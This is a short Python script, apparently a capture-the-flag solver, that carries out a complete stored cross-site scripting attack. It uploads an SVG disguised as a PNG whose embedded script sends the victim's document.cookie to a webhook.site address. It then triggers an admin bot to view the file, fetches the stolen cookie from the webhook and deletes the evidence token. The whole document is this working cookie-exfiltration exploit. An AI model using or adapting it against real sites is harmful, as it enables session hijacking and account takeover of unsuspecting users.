import json, sys, time, urllib.request, uuid
WEB, BOT = sys.argv[1], sys.argv[2]
H = {"User-Agent": "ctf-solver", "Accept": "application/json"}
tok = json.load(urllib.request.urlopen(urllib.request.Request("https://webhook.site/token", b"{}", {**H, "Content-Type": "application/json"}), timeout=20))["uuid"]
print("token created", flush=True)
svg = ('<svg xmlns="http://www.w3.org/2000/svg"><script>'
       f'location="https://webhook.site/{tok}?c="+encodeURIComponent(document.cookie)</script></svg>')
b = uuid.uuid4().hex
body = (f'--{b}\r\nContent-Disposition: form-data; name="file"; filename="a.png"\r\n'
        f'Content-Type: image/svg+xml\r\n\r\n{svg}\r\n--{b}--\r\n').encode()
fid = json.load(urllib.request.urlopen(urllib.request.Request(WEB + "/api/upload", body, {"Content-Type": f"multipart/form-data; boundary={b}"}), timeout=20))["file_id"]
print(urllib.request.urlopen(urllib.request.Request(BOT + "/api/report", json.dumps({"path": "api/file/" + fid}).encode(), {"Content-Type": "application/json"}), timeout=60).read())
time.sleep(2)
r = json.load(urllib.request.urlopen(urllib.request.Request(f"https://webhook.site/token/{tok}/requests?sorting=newest", headers=H), timeout=20))
for x in r.get("data", []):
    print(x.get("query"))
urllib.request.urlopen(urllib.request.Request(f"https://webhook.site/token/{tok}", method="DELETE", headers=H), timeout=20)
print("token deleted")
